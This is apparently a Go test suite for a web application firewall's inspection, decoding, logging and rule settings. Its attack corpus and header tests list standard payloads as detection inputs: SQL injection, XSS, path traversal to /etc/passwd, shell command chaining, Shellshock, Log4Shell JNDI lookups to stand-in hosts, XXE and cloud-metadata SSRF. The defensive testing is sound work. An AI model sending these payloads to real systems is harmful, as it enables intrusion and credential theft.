package traffic

import (
	"bytes"
	"compress/gzip"
	"compress/zlib"
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"strings"
	"testing"
	"time"

	"github.com/NEOSCO-ORG/neosco-launcher/internal/state"
)

func gzipBytes(t *testing.T, s string) string {
	t.Helper()
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	if _, err := io.WriteString(zw, s); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.String()
}

func zlibBytes(t *testing.T, s string) string {
	t.Helper()
	var buf bytes.Buffer
	zw := zlib.NewWriter(&buf)
	if _, err := io.WriteString(zw, s); err != nil {
		t.Fatal(err)
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.String()
}

func TestInspectionAndReplay(t *testing.T) {
	gzipMarker := gzipBytes(t, `{"name":"fixture-marker"}`)
	gzipBenign := gzipBytes(t, `{"name":"benign"}`)
	deflateMarker := zlibBytes(t, `{"name":"fixture-marker"}`)
	gzipBomb := gzipBytes(t, strings.Repeat("a", inspectionLimit*4)+"fixture-marker")

	for _, tc := range []struct {
		mode, media, body, route, query string
		headers                         http.Header
		want                            string
		wantStatus                      int
	}{
		{"detect", "application/json", `{"name":"fixture-marker","secret":"private-value"}`, "submit", "", nil, "detected", 200},
		{"block", "text/plain", "fixture-marker", "submit", "", nil, "blocked", 403},
		{"block", "application/x-www-form-urlencoded", "label=fixture%2Dmarker", "submit", "", nil, "blocked", 403},
		// Malformed percent-escapes (%ZZ and trailing %) alongside valid encodings must still be inspected in both block and detect modes.
		{"block", "application/x-www-form-urlencoded", "_=%ZZ&q=%3Cscript%3E", "submit", "", nil, "blocked", 403},
		{"detect", "application/x-www-form-urlencoded", "_=%ZZ&q=%3Cscript%3E", "submit", "", nil, "detected", 200},
		{"block", "application/x-www-form-urlencoded", "q=union+select&_=%", "submit", "", nil, "blocked", 403},
		{"detect", "application/x-www-form-urlencoded", "q=union%20select&_=%", "submit", "", nil, "detected", 200},
		{"block", "text/plain", "benign", "submit", "_=%ZZ&q=union%20select&key=private-value", nil, "blocked", 403},
		{"detect", "text/plain", "benign", "submit", "_=%ZZ&q=union%20select&key=private-value", nil, "detected", 200},
		{"block", "text/plain", "benign", "submit", "q=%3Cscript%3E&key=private-value&_=%", nil, "blocked", 403},
		{"detect", "text/plain", "benign", "submit", "q=%3Cscript%3E&key=private-value&_=%", nil, "detected", 200},
		{"block", "application/octet-stream", "fixture-marker", "submit", "", nil, "allowed", 200},
		{"block", "multipart/form-data; boundary=example", "fixture-marker", "submit", "", nil, "allowed", 200},
		{"block", "text/plain", "fixture-marker", "skip", "", nil, "allowed", 200},
		{"off", "text/plain", "fixture-marker", "submit", "", nil, "allowed", 200},
		{"detect", "text/plain", strings.Repeat("a", inspectionLimit) + "fixture-marker", "submit", "", nil, "allowed", 200},
		// Spoofed Upgrade headers must not bypass WAF inspection.
		{"block", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Upgrade": {"test-marker"}}, "blocked", 403},
		{"detect", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Upgrade": {"test-marker"}}, "detected", 200},
		{"block", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Connection": {"Upgrade"}, "Upgrade": {"websocket"}}, "blocked", 403},
		// Content-Encoding: identity (including mixed case and multiple headers) must be inspected normally.
		{"block", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Content-Encoding": {"identity"}}, "blocked", 403},
		{"detect", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Content-Encoding": {"IDENTITY"}}, "detected", 200},
		{"block", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Content-Encoding": {"identity", " IDENTITY "}}, "blocked", 403},
		// Supported compressed encodings are decompressed within inspectionLimit and replayed intact.
		{"block", "application/json", gzipMarker, "submit", "", http.Header{"Content-Encoding": {"gzip"}}, "blocked", 403},
		{"detect", "application/json", gzipMarker, "submit", "", http.Header{"Content-Encoding": {"identity, GZIP"}}, "detected", 200},
		{"block", "application/json", gzipBenign, "submit", "", http.Header{"Content-Encoding": {"gzip"}}, "allowed", 200},
		{"block", "application/json", deflateMarker, "submit", "", http.Header{"Content-Encoding": {"deflate"}}, "blocked", 403},
		{"detect", "text/plain", gzipBomb, "submit", "", http.Header{"Content-Encoding": {"gzip"}}, "allowed", 200},
		// Unsupported, stacked, or corrupt Content-Encoding values fail closed in block mode and flag in detect mode.
		{"block", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Content-Encoding": {"br"}}, "blocked", 415},
		{"detect", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Content-Encoding": {"x-custom"}}, "detected", 200},
		{"block", "application/json", `{"name":"fixture-marker"}`, "submit", "", http.Header{"Content-Encoding": {"gzip"}}, "blocked", 415},
		{"block", "application/json", gzipMarker, "submit", "", http.Header{"Content-Encoding": {"gzip, gzip"}}, "blocked", 415},
	} {
		e := &Engine{layers: map[string]string{"*": `{"waf":"` + tc.mode + `","rules":["sample:5:fixture-marker"],"exclude":["/skip"]}`}, cache: map[string]*policy{}}
		query := tc.query
		if query == "" {
			query = "key=private-value"
		}
		r := httptest.NewRequest("POST", "/"+tc.route+"?"+query, strings.NewReader(tc.body))
		r.Header.Set("Content-Type", tc.media)
		for k, vals := range tc.headers {
			for _, v := range vals {
				r.Header.Add(k, v)
			}
		}
		r.Header.Set("Cookie", "private-cookie")
		r.Header.Set("Authorization", "private-auth")
		w := httptest.NewRecorder()
		allowed := allowedRequest(e, w, r, "lab", "site", tc.route)
		if allowed != (tc.want != "blocked") {
			t.Fatal("unexpected decision", tc.mode, tc.media, tc.headers)
		}
		if w.Code != tc.wantStatus {
			t.Fatalf("unexpected status for mode=%s media=%s headers=%v: got %d want %d", tc.mode, tc.media, tc.headers, w.Code, tc.wantStatus)
		}
		raw, err := io.ReadAll(r.Body)
		if err != nil || string(raw) != tc.body {
			t.Fatal("request changed")
		}
		view := e.Events(state.Identity{Global: true}, "")
		if len(view.Events) != 1 || view.Events[0].Action != tc.want {
			t.Fatal(view)
		}
		data, _ := json.Marshal(view)
		if strings.Contains(string(data), "private-") || strings.Contains(string(data), "fixture-marker") {
			t.Fatal("sensitive data in event")
		}
	}
}

func TestWebSocketUpgradeAllowed(t *testing.T) {
	e := &Engine{layers: map[string]string{"*": `{"waf":"block","rules":["sample:5:fixture-marker"]}`}, cache: map[string]*policy{}}
	r := httptest.NewRequest("GET", "/ws", nil)
	r.Header.Set("Connection", "keep-alive, Upgrade")
	r.Header.Set("Upgrade", "websocket")
	w := httptest.NewRecorder()
	if !allowedRequest(e, w, r, "lab", "site", "ws") {
		t.Fatalf("legitimate WebSocket upgrade rejected with status %d", w.Code)
	}
	if w.Code != 200 {
		t.Fatalf("unexpected status %d", w.Code)
	}
}
func TestEventIsolationAndCursors(t *testing.T) {
	e := &Engine{}
	ip := netip.MustParseAddr("192.0.2.1")
	when := time.Now()
	signal := Event{Environment: "lab", App: "one", Action: "detected"}
	e.history.record(signal, ip, when)
	e.history.record(Event{Environment: "other", App: "two", Action: "blocked"}, ip, when)
	user := state.Identity{Roles: map[string]string{"lab": "operator"}}
	view := e.Events(user, "")
	if !view.Reset || len(view.Events) != 1 || view.Counts["blocked"] != 0 || view.Events[0].Address != "" || view.Events[0].Client == "" {
		t.Fatal(view)
	}
	if again := e.Events(user, view.Cursor); again.Reset || len(again.Events) != 0 {
		t.Fatal("duplicate replay")
	}
	e.history.record(signal, ip, when.Add(24*time.Hour))
	next := e.Events(user, view.Cursor)
	if len(next.Events) != 1 || next.Events[0].Client == view.Events[0].Client {
		t.Fatal("rotation")
	}
	user.Roles["lab"] = "viewer"
	if summary := e.Events(user, ""); len(summary.Events) != 0 || summary.Counts["detected"] != 2 {
		t.Fatal("viewer scope")
	}
	user.Roles["lab"] = "admin"
	for range capacity + 1 {
		e.history.record(signal, ip, when)
	}
	replay := e.Events(user, next.Cursor)
	if !replay.Reset || len(replay.Events) != capacity || replay.Events[0].Address != ip.String() {
		t.Fatal("bounded history")
	}
}
func TestScoringAndValidation(t *testing.T) {
	p, view := resolve(map[string]string{"*": `{"rules":["marker:2:example"]}`}, "", "")
	matches, score := p.inspect("/example", "item=example", "example")
	if view.Invalid || len(matches) != 1 || score != 2 {
		t.Fatal("duplicate contribution")
	}
	if _, score = p.inspect("/", "item=%3Cscript%3E", ""); score != 5 {
		t.Fatal("encoded match")
	}
	for _, query := range []string{
		"_=%ZZ&q=union%20select",
		"q=union%20select&_=%",
		"q=union+select&_=%2",
		"_=%ZZ&item=%3Cscript%3E",
		"item=%%3Cscript%3E",
	} {
		if _, score = p.inspect("/", query, ""); score != 5 {
			t.Fatalf("malformed escape query %q: got score %d want 5", query, score)
		}
	}
	// Raw encoded patterns also match without double-counting when both raw and decoded match.
	rawPolicy, _ := resolve(map[string]string{"*": `{"rules":["raw-esc:4:%3Cscript%3E"]}`}, "", "")
	if matches, score = rawPolicy.inspect("/", "_=%ZZ&item=%3Cscript%3E", ""); score != 9 || len(matches) != 2 {
		t.Fatalf("expected raw and decoded matches without duplication, got matches=%v score=%d", matches, score)
	}
	for _, tc := range []struct {
		in, want string
	}{
		{"", ""},
		{"plain", "plain"},
		{"a+b%20c", "a b c"},
		{"_=%ZZ&q=union%20select", "_=%ZZ&q=union select"},
		{"a=%2&b=%3Cscript%3E&c=%", "a=%2&b=<script>&c=%"},
		{"%%3Cscript%3E", "%<script>"},
	} {
		if got := tolerantQueryUnescape(tc.in); got != tc.want {
			t.Fatalf("tolerantQueryUnescape(%q) = %q, want %q", tc.in, got, tc.want)
		}
	}
	for _, raw := range []string{`{"threshold":0}`, `{"waf":"unknown"}`, `{"rules":["name:2:["]}`, `{"rules":["dup:2:x","dup:3:y"]}`, `{"exclude":["relative"]}`} {
		if _, _, err := merge(defaults(), "*", raw); err != ErrPolicy {
			t.Fatal("invalid WAF rule accepted")
		}
	}
}

func TestAdmitEnrichesEventAndMatchTargets(t *testing.T) {
	e := &Engine{
		layers: map[string]string{
			"*":       `{"trusted":["127.0.0.1"],"waf":"block","rules":["path-rule:5:forbidden-path","query-rule:5:forbidden-query","body-rule:5:forbidden-body"]}`,
			"lab/det": `{"waf":"detect"}`,
		},
		cache: map[string]*policy{},
	}
	e.countries.current.Store(&countryTable{
		networks: map[netip.Prefix]string{netip.MustParsePrefix("192.0.2.0/24"): "CA"},
		widths:   []int{24},
	})

	run := func(app, method, route, rawURL, body, encoding string) Event {
		t.Helper()
		var r *http.Request
		if body != "" {
			r = httptest.NewRequest(method, rawURL, strings.NewReader(body))
			r.Header.Set("Content-Type", "text/plain")
		} else {
			r = httptest.NewRequest(method, rawURL, nil)
		}
		if encoding != "" {
			r.Header.Set("Content-Encoding", encoding)
		}
		r.Host = "portal.example.test"
		r.RemoteAddr = "127.0.0.1:44321"
		r.Header.Set("X-Forwarded-For", "192.0.2.42")
		w := httptest.NewRecorder()
		_ = allowedRequest(e, w, r, "lab", app, route)
		view := e.Events(state.Identity{Global: true}, "")
		return view.Events[len(view.Events)-1]
	}

	// 1. Allowed request
	ev := run("app", "GET", "items/list", "http://portal.example.test/items/list?token=secret-query#frag", "", "")
	if ev.Action != "allowed" || ev.Method != "GET" || ev.Path != "/items/list" || ev.Host != "portal.example.test" || ev.Status != 200 || ev.Country != "CA" {
		t.Fatalf("unexpected allowed event: %+v", ev)
	}
	if strings.Contains(ev.Path, "secret-query") || strings.Contains(ev.Path, "frag") {
		t.Fatalf("query/fragment leaked into path: %q", ev.Path)
	}

	// 2. Detected request matching path
	ev = run("det", "GET", "forbidden-path", "http://portal.example.test/forbidden-path?secret=1", "", "")
	if ev.Action != "detected" || ev.Status != 200 || ev.Path != "/forbidden-path" || ev.Country != "CA" || len(ev.Matches) != 1 || ev.Matches[0].Target != "path" {
		t.Fatalf("unexpected path-detected event: %+v", ev)
	}

	// 3. Blocked request matching query
	ev = run("app", "POST", "search", "http://portal.example.test/search?q=forbidden-query", "", "")
	if ev.Action != "blocked" || ev.Status != 403 || ev.Method != "POST" || ev.Path != "/search" || len(ev.Matches) != 1 || ev.Matches[0].Target != "query" {
		t.Fatalf("unexpected query-blocked event: %+v", ev)
	}

	// 4. Blocked request matching body
	ev = run("app", "PUT", "submit", "http://portal.example.test/submit?safe=1", "payload forbidden-body here", "")
	if ev.Action != "blocked" || ev.Status != 403 || ev.Method != "PUT" || ev.Path != "/submit" || len(ev.Matches) != 1 || ev.Matches[0].Target != "body" {
		t.Fatalf("unexpected body-blocked event: %+v", ev)
	}

	// 5. Blocked request with unsupported encoding
	ev = run("app", "POST", "upload", "http://portal.example.test/upload", "raw-data", "br")
	if ev.Action != "blocked" || ev.Status != 415 || ev.Path != "/upload" || len(ev.Matches) != 1 || ev.Matches[0].ID != "unsupported-encoding" || ev.Matches[0].Target != "encoding" {
		t.Fatalf("unexpected encoding-blocked event: %+v", ev)
	}
}

func TestWAFCorpusMeasurement(t *testing.T) {
	p, view := resolve(map[string]string{"*": `{"waf":"block"}`}, "", "")
	if view.Invalid {
		t.Fatal("default policy invalid")
	}
	if p.WAFParanoia != 1 || p.Threshold != 5 {
		t.Fatalf("unexpected defaults: paranoia=%d threshold=%d", p.WAFParanoia, p.Threshold)
	}

	type sample struct {
		name    string
		method  string
		path    string
		query   string
		body    string
		headers http.Header
	}

	attacks := []sample{
		{name: "sqli-union", method: "GET", path: "/items", query: "id=1'+UNION+SELECT+username,password+FROM+users--"},
		{name: "sqli-tautology", method: "POST", path: "/login", body: `{"user":"admin' OR '1'='1","pass":"x"}`},
		{name: "sqli-time-blind", method: "GET", path: "/search", query: "q=1'+AND+SLEEP(5)--"},
		{name: "sqli-stacked-drop", method: "POST", path: "/api/run", body: `{"id":"1; DROP TABLE users;--"}`},
		{name: "sqli-schema-probe", method: "GET", path: "/api/data", query: "col=information_schema.tables"},
		{name: "xss-script-tag", method: "GET", path: "/search", query: "q=<script>alert(1)</script>"},
		{name: "xss-event-handler", method: "POST", path: "/comment", body: `{"text":"<img src=x onerror=alert(1)>"}`},
		{name: "xss-active-uri", method: "GET", path: "/redirect", query: "next=javascript:alert(document.cookie)"},
		{name: "xss-double-encoded", method: "GET", path: "/search", query: "q=%253Cscript%253Ealert(1)%253C/script%253E"},
		{name: "xss-json-unicode", method: "POST", path: "/comment", body: `{"text":"\u003cscript\u003ealert(1)\u003c/script\u003e"}`},
		{name: "lfi-traversal", method: "GET", path: "/files/../../../../etc/passwd"},
		{name: "lfi-encoded-traversal", method: "GET", path: "/download", query: "file=%2e%2e%2f%2e%2e%2fetc%2fshadow"},
		{name: "lfi-php-wrapper", method: "GET", path: "/view", query: "page=php://filter/convert.base64-encode/resource=index.php"},
		{name: "rce-cmd-chain", method: "GET", path: "/ping", query: "host=127.0.0.1;cat+/etc/passwd"},
		{name: "rce-shellshock-header", method: "GET", path: "/", headers: http.Header{"User-Agent": {"() { :; }; /bin/bash -c 'id'"}}},
		{name: "java-log4shell-header", method: "GET", path: "/api", headers: http.Header{"X-Api-Version": {"${jndi:ldap://evil.example/a}"}}},
		{name: "protocol-ssti", method: "GET", path: "/render", query: "tpl={{7*7}}"},
		{name: "protocol-xxe", method: "POST", path: "/xml", body: `<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><r>&xxe;</r>`},
		{name: "ssrf-cloud-metadata", method: "POST", path: "/fetch", body: `{"url":"http://169.254.169.254/latest/meta-data/"}`},
		{name: "cookie-sqli-union", method: "GET", path: "/account", headers: http.Header{"Cookie": {"session=abc' UNION SELECT 1,2,3--"}}},
	}

	benign := []sample{
		{name: "benign-search", method: "GET", path: "/search", query: "q=quarterly+sales+report&page=2&sort=desc"},
		{name: "benign-json-profile", method: "POST", path: "/api/profile", body: `{"name":"Alice O'Connor","bio":"Software engineer working on union negotiations & select committees","email":"alice@example.com"}`},
		{name: "benign-form-contact", method: "POST", path: "/contact", body: "name=Bob Smith&message=Hello, please call me at 555-0199. Thanks!"},
		{name: "benign-browser-headers", method: "GET", path: "/dashboard", headers: http.Header{
			"User-Agent": {"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36"},
			"Accept":     {"text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"},
			"Cookie":     {"theme=dark; session_id=9f8e7d6c5b4a"},
		}},
		{name: "benign-notes-json", method: "POST", path: "/api/notes", body: `{"title":"Meeting Notes (2026-12-26)","body":"Discussed 2+2=4, file paths like docs/guide.md, and CSS color: #fff;"}`},
	}

	attacksDetected := 0
	for _, tc := range attacks {
		matches, score := p.inspectRequest(tc.path, tc.query, tc.body, tc.headers)
		if score >= p.Threshold {
			attacksDetected++
		} else {
			t.Logf("missed attack %s: score=%d matches=%v", tc.name, score, matches)
		}
	}

	benignFP := 0
	for _, tc := range benign {
		matches, score := p.inspectRequest(tc.path, tc.query, tc.body, tc.headers)
		if len(matches) > 0 || score > 0 {
			benignFP++
			t.Errorf("benign false positive %s: score=%d matches=%v", tc.name, score, matches)
		}
	}

	t.Logf("WAF corpus measurement: attacks_threshold=%d/%d benign_fp=%d/%d", attacksDetected, len(attacks), benignFP, len(benign))
	if attacksDetected < 18 {
		t.Fatalf("expected at least 18/%d attacks detected at threshold %d, got %d", len(attacks), p.Threshold, attacksDetected)
	}
	if benignFP != 0 {
		t.Fatalf("expected 0/%d benign false positives, got %d", len(benign), benignFP)
	}
}

func TestWAFHeadersCookiesAndMultiPassDecoding(t *testing.T) {
	e := &Engine{layers: map[string]string{"*": `{"waf":"block"}`}, cache: map[string]*policy{}}

	cases := []struct {
		name    string
		target  string
		body    string
		media   string
		headers http.Header
	}{
		{
			name:    "header-jndi",
			target:  "/api/v1/items",
			headers: http.Header{"X-Custom": {"${jndi:ldap://secret-leak.example/x}"}},
		},
		{
			name:    "cookie-xss",
			target:  "/profile",
			headers: http.Header{"Cookie": {"prefs=<svg onload=alert(1)>; secret=private-cookie"}},
		},
		{
			name:   "double-url-encoded-path",
			target: "/files/%252e%252e%252f%252e%252e%252fetc%252fpasswd",
		},
		{
			name:   "json-unicode-body",
			target: "/api/post",
			media:  "application/json",
			body:   `{"msg":"\u003cscript\u003ealert(1)\u003c/script\u003e","token":"private-body"}`,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var bodyReader io.Reader
			if tc.body != "" {
				bodyReader = strings.NewReader(tc.body)
			}
			r := httptest.NewRequest("POST", tc.target, bodyReader)
			if tc.media != "" {
				r.Header.Set("Content-Type", tc.media)
			}
			for k, vals := range tc.headers {
				for _, v := range vals {
					r.Header.Add(k, v)
				}
			}
			w := httptest.NewRecorder()
			if allowedRequest(e, w, r, "lab", "site", strings.TrimPrefix(r.URL.Path, "/")) {
				t.Fatalf("expected %s to be blocked", tc.name)
			}
			if w.Code != http.StatusForbidden {
				t.Fatalf("expected 403 for %s, got %d", tc.name, w.Code)
			}
			view := e.Events(state.Identity{Global: true}, "")
			data, _ := json.Marshal(view)
			if strings.Contains(string(data), "private-") || strings.Contains(string(data), "secret-leak") {
				t.Fatalf("sensitive request data leaked into event: %s", data)
			}
		})
	}
}

func TestWAFParanoiaCategoriesDisabledAndCustomLimit(t *testing.T) {
	// Paranoia level 1 vs 2 vs 3 vs 4
	p1, _ := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":1}`}, "", "")
	p2, _ := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":2}`}, "", "")
	p3, _ := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":3}`}, "", "")
	p4, _ := resolve(map[string]string{"*": `{"waf":"block","wafParanoia":4}`}, "", "")

	if _, s := p1.inspect("/", "q=document.cookie", ""); s != 0 {
		t.Fatalf("expected paranoia 1 not to match dom-sink, got score %d", s)
	}
	if _, s := p2.inspect("/", "q=document.cookie", ""); s == 0 {
		t.Fatal("expected paranoia 2 to match dom-sink")
	}
	if _, s := p2.inspect("/", "q=select+name+from+users", ""); s != 0 {
		t.Fatalf("expected paranoia 2 not to match strict SQL keywords, got score %d", s)
	}
	if _, s := p3.inspect("/", "q=select+name+from+users", ""); s == 0 {
		t.Fatal("expected paranoia 3 to match strict SQL keywords")
	}
	if _, s := p3.inspect("/", "q=foo&&bar", ""); s != 0 {
		t.Fatalf("expected paranoia 3 not to match strict shell metachars, got score %d", s)
	}
	if _, s := p4.inspect("/", "q=foo&&bar", ""); s == 0 {
		t.Fatal("expected paranoia 4 to match strict shell metachars")
	}

	// Category toggle
	noSQLi, _ := resolve(map[string]string{"*": `{"wafCategories":["xss"]}`}, "", "")
	if _, s := noSQLi.inspect("/", "q=1+UNION+SELECT+1", ""); s != 0 {
		t.Fatalf("expected sqli category disabled, got score %d", s)
	}
	if _, s := noSQLi.inspect("/", "q=<script>", ""); s != 5 {
		t.Fatalf("expected xss category still enabled, got score %d", s)
	}

	// Disabled curated rule ID
	disabledScript, _ := resolve(map[string]string{"*": `{"wafDisabledRules":["script-element"]}`}, "", "")
	if _, s := disabledScript.inspect("/", "q=<script>", ""); s != 0 {
		t.Fatalf("expected script-element disabled, got score %d", s)
	}

	// Custom rule limit raised from 16 to 64
	rules64 := make([]string, 64)
	for i := range rules64 {
		rules64[i] = "custom-" + strings.Repeat("a", 1) + string(rune('a'+(i/26))) + string(rune('a'+(i%26))) + ":5:pattern-" + string(rune('a'+(i/26))) + string(rune('a'+(i%26)))
	}
	raw64, _ := json.Marshal(map[string]any{"rules": rules64})
	if _, _, err := merge(defaults(), "*", string(raw64)); err != nil {
		t.Fatalf("expected 64 custom rules to be accepted, got %v", err)
	}
	rules65 := append(rules64, "custom-extra:5:pattern-extra")
	raw65, _ := json.Marshal(map[string]any{"rules": rules65})
	if _, _, err := merge(defaults(), "*", string(raw65)); err != ErrPolicy {
		t.Fatalf("expected 65 custom rules to be rejected, got %v", err)
	}

	// weaker() checks for paranoia, categories, and disabled rule IDs
	base := defaults()
	base.WAFParanoia = 2
	lowerParanoia := base
	lowerParanoia.WAFParanoia = 1
	if !weaker(base, lowerParanoia) {
		t.Fatal("expected lowering paranoia to be flagged as weaker")
	}
	higherParanoia := base
	higherParanoia.WAFParanoia = 3
	if weaker(base, higherParanoia) {
		t.Fatal("expected raising paranoia not to be flagged as weaker")
	}

	fewerCategories := base
	fewerCategories.WAFCategories = []string{"sqli"}
	if !weaker(base, fewerCategories) {
		t.Fatal("expected disabling a category to be flagged as weaker")
	}

	disabledRule := base
	disabledRule.WAFDisabledRules = []string{"script-element"}
	if !weaker(base, disabledRule) {
		t.Fatal("expected disabling a curated rule ID to be flagged as weaker")
	}

	// Per-scope inheritance and overrides across global -> env -> app
	layers := map[string]string{
		"*":       `{"waf":"block","wafParanoia":2}`,
		"lab":     `{"wafCategories":["sqli","xss"]}`,
		"lab/app": `{"wafDisabledRules":["script-element"]}`,
	}
	pApp, vApp := resolve(layers, "lab", "app")
	if vApp.Invalid || pApp.WAF != "block" || pApp.WAFParanoia != 2 || len(pApp.WAFCategories) != 2 || len(pApp.WAFDisabledRules) != 1 {
		t.Fatalf("unexpected resolved app policy: %+v", pApp.Settings)
	}
	if vApp.Warning == "" {
		t.Fatal("expected weaker warning when app disables a curated rule ID")
	}
}

func TestRuleScopedExclusionsAndCuratedRules(t *testing.T) {
	p, view := resolve(map[string]string{
		"*": `{"waf":"block","threshold":3,"exclude":["active-uri:/editor/preview","/legacy-skip"]}`,
	}, "", "")
	if view.Invalid {
		t.Fatal("expected valid policy")
	}
	if len(view.CuratedRules) != 4 {
		t.Fatalf("expected 4 curated rules, got %d", len(view.CuratedRules))
	}
	// active-uri is suppressed on /editor/preview
	matches, score := p.inspect("/editor/preview", "url=javascript:alert(1)", "")
	if len(matches) != 0 || score != 0 {
		t.Fatalf("expected active-uri excluded on /editor/preview, got %v (score %d)", matches, score)
	}
	// sql-union and script-element remain active on /editor/preview
	matches, score = p.inspect("/editor/preview", "q=UNION+SELECT+1", "<script>x</script>")
	if score != 10 || len(matches) != 2 {
		t.Fatalf("expected sql-union and script-element on /editor/preview, got %v (score %d)", matches, score)
	}
	// active-uri still triggers on other paths
	matches, score = p.inspect("/other", "url=javascript:alert(1)", "")
	if len(matches) != 1 || matches[0].ID != "active-uri" || score != 3 {
		t.Fatalf("expected active-uri on /other, got %v (score %d)", matches, score)
	}
	// legacy whole-path exclude still suppresses all rules on /legacy-skip
	matches, score = p.inspect("/legacy-skip", "q=UNION+SELECT+1", "<script>x</script>")
	if len(matches) != 0 || score != 0 {
		t.Fatalf("expected legacy whole-path exclude to bypass all rules, got %v", matches)
	}

	// Disabled curated rules
	p2, view2 := resolve(map[string]string{
		"*": `{"waf":"block","threshold":3,"disabledRules":["active-uri"]}`,
	}, "", "")
	if view2.Invalid {
		t.Fatal("expected valid disabledRules policy")
	}
	if view2.Warning == "" {
		t.Fatal("expected weakening warning when disabling curated rule")
	}
	matches, score = p2.inspect("/any", "url=javascript:alert(1)", "")
	if len(matches) != 0 || score != 0 {
		t.Fatalf("expected disabled curated rule not to match, got %v", matches)
	}
	matches, score = p2.inspect("/any", "", "<script>x</script>")
	if len(matches) != 1 || matches[0].ID != "script-element" || score != 5 {
		t.Fatalf("expected other curated rules to stay active, got %v", matches)
	}
	if !weaker(defaults(), Settings{WAF: "detect", Threshold: 5, Stages: defaults().Stages, Exclude: []string{"active-uri:/editor/preview"}}) {
		t.Fatal("expected rule-scoped exclusion to be flagged as weaker")
	}
	if !weaker(defaults(), Settings{WAF: "detect", Threshold: 5, Stages: defaults().Stages, DisabledRules: []string{"active-uri"}}) {
		t.Fatal("expected disabled curated rule to be flagged as weaker")
	}

	// ValidateTransfer with legacy exclude, rule-scoped exclude, disabledRules, and invalid exclude
	e := &Engine{layers: map[string]string{"*": `{}`}, cache: map[string]*policy{}}
	validPortable := state.Portable{
		Key: "lab",
		Overrides: []state.ScopedSettings{
			{App: "app1", Policy: json.RawMessage(`{"exclude":["/legacy","active-uri:/editor/preview"],"disabledRules":["parent-directory"]}`)},
		},
	}
	if err := e.ValidateTransfer(validPortable); err != nil {
		t.Fatalf("ValidateTransfer rejected valid policy: %v", err)
	}
	invalidPortable := state.Portable{
		Key: "lab",
		Overrides: []state.ScopedSettings{
			{App: "app1", Policy: json.RawMessage(`{"exclude":["active-uri:/bad?q=1"]}`)},
		},
	}
	if err := e.ValidateTransfer(invalidPortable); err != ErrPolicy {
		t.Fatalf("ValidateTransfer accepted invalid exclusion: %v", err)
	}

	// Event records query-stripped path and never leaks query string
	e2 := &Engine{layers: map[string]string{"*": `{"waf":"detect","threshold":3}`}, cache: map[string]*policy{}}
	r := httptest.NewRequest("GET", "/editor/preview?secret=top-secret&x=javascript:1", nil)
	w := httptest.NewRecorder()
	if !allowedRequest(e2, w, r, "lab", "site", "editor/preview") {
		t.Fatal("expected detect mode to allow")
	}
	evView := e2.Events(state.Identity{Roles: map[string]string{"lab": "operator"}}, "")
	if len(evView.Events) != 1 || evView.Events[0].Path != "/editor/preview" {
		t.Fatalf("expected query-stripped path /editor/preview, got %+v", evView.Events)
	}
	viewerView := e2.Events(state.Identity{Roles: map[string]string{"lab": "viewer"}}, "")
	if len(viewerView.Events) != 0 || viewerView.Counts["detected"] != 1 {
		t.Fatalf("viewer should only receive aggregate counts, got %+v", viewerView)
	}
}
